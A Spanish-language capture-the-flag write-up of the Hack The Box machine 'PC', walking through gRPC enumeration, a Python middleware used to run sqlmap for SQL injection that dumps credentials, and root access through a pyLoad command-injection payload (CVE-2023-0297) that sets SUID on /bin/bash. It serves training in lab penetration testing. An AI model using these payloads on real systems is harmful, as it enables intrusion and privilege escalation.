---
title: 'Writeup - Máquina «PC» de Hack The Box'
description: 'Resolución paso a paso de la máquina «PC» de Hack The Box.'
publishedAt: '2023-07-10'
readTimeMinutes: 23
category: 'WriteUp'
tags: [HackTheBox, gRPC, Python, Linux]
image: './pc.webp'
thumbnail: './thumbnail.svg'
featured: false
---

La marca **######** indica que se omitió información por motivos prácticos.

## Enumeración remota

### Puertos

Primero se comprueba con un ping si el host responde.

```bash
$ ping -c 1 10.10.11.214
PING 10.10.11.214 (10.10.11.214) 56(84) bytes of data.
64 bytes from 10.10.11.214: icmp_seq=1 ttl=63 time=226 ms

--- 10.10.11.214 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 225.810/225.810/225.810/0.000 ms
```

A continuación, se escanean los puertos de la máquina. En este caso se utiliza el parámetro `-Pn` para omitir la detección previa del host, ya que esta puede fallar al usar una **VPN**.

```bash
$ nmap 10.10.11.214 -Pn
Nmap scan report for 10.10.11.214
Host is up (0.16s latency).
Not shown: 999 filtered tcp ports (no-response)
PORT   STATE SERVICE
22/tcp open  ssh

Nmap done: 1 IP address (1 host up) scanned in 16.40 seconds
```

El escaneo básico aporta poca información en este CTF. El análisis abarca los **65 535** puertos TCP con `-p1-65535`. Dado que se trata de un entorno controlado, se utiliza la plantilla de temporización `-T` con el valor `5`. La opción `-A` incluye la detección del sistema operativo y de las versiones de los servicios, la ejecución de scripts básicos de reconocimiento y el trazado de la ruta.

```bash
$ nmap -p1-65535 -A -T5 10.10.11.214 -Pn
Starting Nmap 7.93 ( https://nmap.org ) at 2023-07-10 16:41 CST
Nmap scan report for 10.10.11.214
Host is up (0.16s latency).
Not shown: 65533 filtered tcp ports (no-response)
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 91bf44edea1e3224301f532cea71e5ef (RSA)
|   256 8486a6e204abdff71d456ccf395809de (ECDSA)
|_  256 1aa89572515e8e3cf180f542fd0a281c (ED25519)
50051/tcp open  unknown
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service
######
```

Hay un puerto abierto cuyo servicio `nmap` no reconoce. En estos casos se puede obtener más información con `netcat`, ya sea con la versión tradicional, la de **OpenBSD** o la variante de `nmap`.

```bash
$ nc -nv 10.10.11.214 50051
Ncat: Version 7.92 ( https://nmap.org/ncat )
Ncat: Connected to 10.10.11.214:50051.
???
```

Al establecer la conexión, aparecen tres signos de interrogación y, al cabo de un tiempo, se recibe el siguiente mensaje:

* `@Did not receive HTTP/2 settings before handshake timeout`

El primer resultado de la búsqueda sobre este **error** lo relaciona con **gRPC** y **HTTP/2**.
![Error de HTTP/2 en la conexión con Netcat](./http2-error.webp)

### gRPC

La página del servicio [grpc.io](https://grpc.io/) confirma que utiliza **HTTP/2**. En este caso, la comunicación con el servicio se realiza mediante [grpcurl](https://github.com/fullstorydev/grpcurl) en lugar de un navegador web o `curl`. Otras opciones son [Postman](https://www.postman.com/downloads/) y [gRPC UI](https://github.com/fullstorydev/grpcui).

```bash
$ ./grpcurl -v -plaintext 10.10.11.214:50051 list
SimpleApp
grpc.reflection.v1alpha.ServerReflection
```

El servicio se llama **SimpleApp** y, al igual que una clase en programación orientada a objetos, tiene métodos que se pueden enumerar.

```bash
$ ./grpcurl -v -plaintext 10.10.11.214:50051 describe SimpleApp
SimpleApp is a service:
service SimpleApp {
  rpc LoginUser ( .LoginUserRequest ) returns ( .LoginUserResponse );
  rpc RegisterUser ( .RegisterUserRequest ) returns ( .RegisterUserResponse );
  rpc getInfo ( .getInfoRequest ) returns ( .getInfoResponse );
}
```

De los tres métodos, el más interesante es `getInfo`. A continuación, se examinan por separado el contenido de la solicitud (**Request**) y el de la respuesta (**Response**).

```bash
$ ./grpcurl -v -plaintext 10.10.11.214:50051 describe .getInfoRequest
getInfoRequest is a message:
message getInfoRequest {
  string id = 1;
}
```

La prueba consiste en enviar datos al campo `id` del método `getInfo`.

```bash
$ ./grpcurl -plaintext -d '{"id":"1"}' 10.10.11.214:50051 SimpleApp/getInfo
{
  "message": "Authorization Error.Missing 'token' header"
}
```

El servicio solicita una **cabecera de autorización**. Los métodos **Login** y **Register** podrían proporcionar el **token** necesario, por lo que se examinan a continuación.

```bash
$ ./grpcurl -v -plaintext 10.10.11.214:50051 describe .RegisterUserRequest
RegisterUserRequest is a message:
message RegisterUserRequest {
  string username = 1;
  string password = 2;
}
```

```bash
$ ./grpcurl -v -plaintext 10.10.11.214:50051 describe .LoginUserRequest
LoginUserRequest is a message:
message LoginUserRequest {
  string username = 1;
  string password = 2;
}
```

Tanto **Login** como **Register** incluyen los campos `username` y `password`. Primero se registra la cuenta y luego se inicia sesión.

```bash
$ ./grpcurl -plaintext -d '{"username":"test", "password":"test1234"}' 10.10.11.214:50051 SimpleApp/RegisterUser
{
  "message": "Account created for user test!"
}
```

Una vez creada la cuenta, la respuesta al iniciar sesión solo muestra `{"message": "Your id is 575."}`. Sin embargo, se necesita un **token**. La opción `-v` activa el modo detallado y muestra más información sobre la respuesta.

```bash
$ ./grpcurl -v -plaintext -d '{"username":"test", "password":"test1234"}' 10.10.11.214:50051 SimpleApp/LoginUser

Resolved method descriptor:
rpc LoginUser ( .LoginUserRequest ) returns ( .LoginUserResponse );

Request metadata to send:
(empty)

Response headers received:
content-type: application/grpc
grpc-accept-encoding: identity, deflate, gzip

Response contents:
{
  "message": "Your id is 301."
}

Response trailers received:
token: b'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoidGVzdCIsImV4cCI6MTY4NDg5NDM3N30.G4s9n9jOqSx91Nu8Kn2My0cC8SphTxefVYG6nazeWiI'
Sent 1 request and received 1 response
```

Ahora el token aparece en la respuesta. La prueba de `getInfo` utiliza ese token y el `id` devuelto por el servicio.

```bash
$ ./grpcurl -plaintext -H "token: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoidGVzdCIsImV4cCI6MTY4NDg5NDY5MH0.5gYk1d4TAeoDL7TfQFBxMTmJ30-7bffbgoQBqF0-QEM" -d '{"id":"301"}' 10.10.11.214:50051 SimpleApp/getInfo
{
  "message": "Will update soon."
}
```

El servicio devuelve un mensaje. En este caso, la cuenta se elimina al cabo de un tiempo, por lo que es necesario registrarse e iniciar sesión de nuevo.

## Usuario con privilegios limitados

### SQLi

La presencia de un **id** sugiere que el servicio podría consultar una base de datos. En este caso, el servidor utiliza **SQLite**. La enumeración manual resulta tediosa. Aunque es posible realizar pruebas de **inyección SQL** con `sqlmap` mediante una interfaz web para **gRPC**, en este ejercicio se opta por desarrollar un script.

### Middleware

El script se basa en el [middleware](https://marcvspt.github.io/posts/middleware-para-sqli/#script-middleware-1) descrito en un artículo anterior. Recibe tráfico **HTTP** en `localhost` y lo redirige al servicio **gRPC** de la máquina remota. La principal diferencia es la inclusión del **token de autorización**.

```python
from http.server import SimpleHTTPRequestHandler
from socketserver import TCPServer
from urllib.parse import urlparse
from grpc import insecure_channel
import simpleapp_pb2
import simpleapp_pb2_grpc
import sys
import signal
import argparse

def signal_handler(sig, frame):
    print('[!] Exiting\n')
    sys.exit(1)

def send_grpc(payload):
    meta = [('token', f'%s' % args.token)]
    channel = insecure_channel(f'%s:%d' % (args.ip, args.rport))
    stub = simpleapp_pb2_grpc.SimpleAppStub(channel)
    request = simpleapp_pb2.getInfoRequest(id=payload)

    response = stub.getInfo(request,metadata=meta)

    if response:
        return response
    else:
        return ''

def middleware_server(lport,content_type="text/plain"):
    class CustomHandler(SimpleHTTPRequestHandler):
        def do_GET(self) -> None:
            self.send_response(200)
            try:
                payload = urlparse(self.path).query.split('=',1)[1]
            except IndexError:
                payload = False

            if payload:
                content = send_grpc(payload)
            else:
                content = 'No parameters specified!'

            self.send_header("Content-type", content_type)
            self.end_headers()
            self.wfile.write(content.message.encode())
            return

    class _TCPServer(TCPServer):
        allow_reuse_address = True

    httpd = _TCPServer(lport, CustomHandler)
    httpd.serve_forever()

if __name__ == "__main__":
    signal.signal(signal.SIGINT, signal_handler)

    parser = argparse.ArgumentParser(description='Middleware: HTTP to gRPC')
    parser.add_argument('-i', '--ip', dest='ip', type=str, help='gRPC server IP', required=True)
    parser.add_argument('-p', '--port', dest='rport', type=int, help='gRPC server port', required=True, default=50051)
    parser.add_argument('-t', '--token', dest='token', type=str, help='Token for authentication', required=True)
    parser.add_argument('--lport', dest='lport', type=int, help='Local port for HTTP', required=False, default=8181)
    args = parser.parse_args()

    try:
        print("[+] Starting MiddleWare HTTP->gRPC Server")
        print("[+] Send payloads in http://localhost:%s/?id=*" % args.lport)
        middleware_server(('0.0.0.0',args.lport))
    except KeyboardInterrupt:
        pass
```

Las dependencias se instalan con `pip3 install grpcio grpcio-tools`. La primera se utiliza en el **middleware** y la segunda permite crear los archivos `pb2` y `pb2_grpc` a partir de un archivo `.proto`. Este último describe los métodos del servicio identificados al principio con `grpcurl` u otras herramientas.

En este ejemplo, el archivo se llama `simpleapp.proto`.

```proto
syntax = "proto3";

service SimpleApp {
  rpc LoginUser (LoginUserRequest) returns (LoginUserResponse);
  rpc RegisterUser (RegisterUserRequest) returns (RegisterUserResponse);
  rpc getInfo (getInfoRequest) returns (getInfoResponse);
}

message LoginUserRequest {
  string username = 1;
  string password = 2;
}

message LoginUserResponse {
  string message = 1;
}

message RegisterUserRequest {
  string username = 1;
  string password = 2;
}

message RegisterUserResponse {
  string message = 1;
}

message getInfoRequest {
  string id = 1;
}

message getInfoResponse {
  string message = 1;
}
```

A partir de `simpleapp.proto` se generan los scripts y las clases de **Python** que proporcionan los métodos del servicio **gRPC**.

```bash
$ python -m grpc_tools.protoc -I. --python_out=. --grpc_python_out=. simpleapp.proto
```

El script se ejecuta en el directorio donde se crearon los archivos `.py` anteriores. La herramienta requiere tres argumentos:

* `-p` o `--port` para el puerto del servicio **gRPC** remoto.
* `-i` o `--ip` para la IP del servidor **gRPC** remoto.
* `-t` o `--token` para indicar el token de autenticación del método `getInfo`.

El servicio **HTTP** local se inicia por defecto en el puerto `8181`. Este puerto se puede cambiar con `--lport`.

```bash
$ python3 middleware.py -p 50051 -i 10.10.11.214 -t "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoidGVzdCIsImV4cCI6MTY4NDg5NDY5MH0.5gYk1d4TAeoDL7TfQFBxMTmJ30-7bffbgoQBqF0-QEM"

[*] Starting server: "http://localhost:8181/?id=%"
######
```

En esta etapa, `sqlmap` automatiza el proceso. Los registros del script pueden mostrar errores durante las pruebas preliminares de la herramienta.

```bash
$ sqlmap -u "http://localhost:8181/?id=1" --batch --dump-all
######
[18:05:24] [INFO] the back-end DBMS is SQLite
back-end DBMS: SQLite
[18:05:24] [INFO] sqlmap will dump entries of all tables from all databases now
[18:05:24] [INFO] fetching tables for database: 'SQLite_masterdb'
[18:05:25] [INFO] fetching columns for table 'accounts'
[18:05:26] [INFO] fetching entries for table 'accounts'
Database: <current>
Table: accounts
[2 entries]
+------------------------+----------+
| password               | username |
+------------------------+----------+
| admin                  | admin    |
| HereIsYourPassWord1431 | sau      |
+------------------------+----------+

[18:05:26] [INFO] table 'SQLite_masterdb.accounts' dumped to CSV file '/root/.local/share/sqlmap/output/localhost/dump/SQLite_masterdb/accounts.csv'
[18:05:26] [INFO] fetching columns for table 'messages'
[18:05:27] [INFO] fetching entries for table 'messages'
Database: <current>
Table: messages
[1 entry]
+----+----------------------------------------------+----------+
| id | message                                      | username |
+----+----------------------------------------------+----------+
| 1  | The admin is working hard to fix the issues. | admin    |
+----+----------------------------------------------+----------+
######
```

A continuación, se prueba la conexión por **SSH** con el usuario **sau** y la contraseña obtenida.

```bash
$ sshpass -p "HereIsYourPassWord1431" ssh sau@10.10.11.214
#####
sau@pc:~$ ls
user.txt
sau@pc:~$ cat user.txt
a14**************************592
```

## Escalada de privilegios

### Enumeración local

Durante una prueba de penetración, una vez que se tiene acceso a la consola del servidor, conviene revisar qué puertos están abiertos solo en la red local. En este caso aparece el puerto `8000`.

```bash
sau@pc:~$ netstat -nat
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN
tcp        0      0 127.0.0.1:8000          0.0.0.0:*               LISTEN
tcp        0      0 0.0.0.0:9666            0.0.0.0:*               LISTEN
#####
```

### Servicio pyLoad

En este ejemplo, el reenvío de puertos a través de **SSH** permite acceder al puerto remoto `8000` desde el puerto local `80`.

```bash
$ sshpass -p "HereIsYourPassWord1431" ssh -L 80:127.0.0.1:8000 sau@10.10.11.214
```

A continuación, se realiza un escaneo específico de este puerto con Nmap.

```bash
$ nmap -A -p80 localhost
Nmap scan report for localhost (127.0.0.1)
Host is up (0.000039s latency).
Other addresses for localhost (not scanned): ::1

PORT   STATE SERVICE VERSION
80/tcp open  http    CherryPy wsgiserver
|_http-server-header: Cheroot/8.6.0
| http-robots.txt: 1 disallowed entry
|_/
| http-title: Login - pyLoad
|_Requested resource was /login?next=http%3A%2F%2Flocalhost%2F
#####
```

El servicio web presenta un formulario de inicio de sesión. Las pruebas realizadas no permitieron eludir la autenticación.

![Inicio de sesión en pyLoad](./pyload.webp)

### RCE

La investigación sobre las vulnerabilidades de este servicio llevó a un artículo sobre un caso de [ejecución remota de comandos](https://huntr.dev/bounties/3fd606f7-83e1-4265-b083-2e1889a05e65/) en una ruta específica y al [CVE](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2023-0297) correspondiente. El ejemplo de inyección de comandos utiliza `pyimport os;os.system("touch /tmp/pwnd");` con codificación URL. Para ello se utiliza [CyberChef](https://gchq.github.io/CyberChef/). La petición final con `curl` incluye `chmod u+s /bin/bash` para evitar los problemas asociados al envío de una conexión inversa.

Antes de la ejecución, se observa que `bash` no tiene activado el bit **SUID**.

![Permisos de Bash sin el bit SUID](./no-suid.webp)

El campo `jk` de la petición contiene la carga útil.

```bash
sau@pc:~$ curl -i -s -k -X 'POST' -H 'Host: 127.0.0.1:8000' -H $'Content-Type: application/x-www-form-urlencoded' --data-binary 'package=xxx&crypted=AAAA&jk=pyimport%20os%3Bos%2Esystem%28%22chmod%20u%2Bs%20%2Fbin%2Fbash%22%29%3B&passwords=aaaa' 'http://127.0.0.1:8000/flash/addcrypted2'
```

Tras la ejecución, `bash` tiene activado el bit **SUID**. En este caso, `bash -p` abre una consola con los privilegios del propietario del archivo, **root**.

![Permisos de Bash con el bit SUID](./suid.webp)

```bash
sau@pc:~$ bash -p
bash-5.0# cat /root/root.txt
bda**************************681
```
